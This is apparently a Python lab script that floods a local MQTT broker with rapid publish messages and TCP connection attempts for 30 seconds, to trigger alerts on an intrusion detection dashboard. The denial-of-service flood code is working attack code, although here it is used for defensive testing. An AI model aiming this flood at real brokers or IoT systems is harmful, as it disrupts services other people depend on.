import paho.mqtt.client as mqtt
import socket, time, threading

BROKER      = "127.0.0.1"
PORT        = 1883
DURATION    = 30

print(f"[ATTACKER] DoS Flood starting")
print(f"[ATTACKER] Target: {BROKER}:{PORT}")
print(f"[ATTACKER] Duration: {DURATION} seconds")
print(f"[ATTACKER] Watch your IDS dashboard for HIGH severity alerts\n")

def mqtt_flood():
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                         client_id="attacker_flood")
    try:
        client.connect(BROKER, PORT, keepalive=5)
        client.loop_start()
        end_time = time.time() + DURATION
        count = 0
        while time.time() < end_time:
            client.publish("attack/flood", "X" * 100, qos=0)
            count += 1
        print(f"[ATTACKER] Sent {count:,} flood messages")
        client.disconnect()
    except Exception as e:
        print(f"[ATTACKER] Error: {e}")

def tcp_flood():
    end_time = time.time() + DURATION
    count = 0
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.05)
            s.connect((BROKER, PORT))
            s.close()
            count += 1
        except:
            pass
    print(f"[ATTACKER] Made {count:,} rapid TCP connections")

t1 = threading.Thread(target=mqtt_flood, daemon=True)
t2 = threading.Thread(target=tcp_flood,  daemon=True)
t1.start()
t2.start()
t1.join()
t2.join()

print("\n[ATTACKER] DoS attack complete.")
print("[ATTACKER] Check your dashboard — should show HIGH severity anomalies.")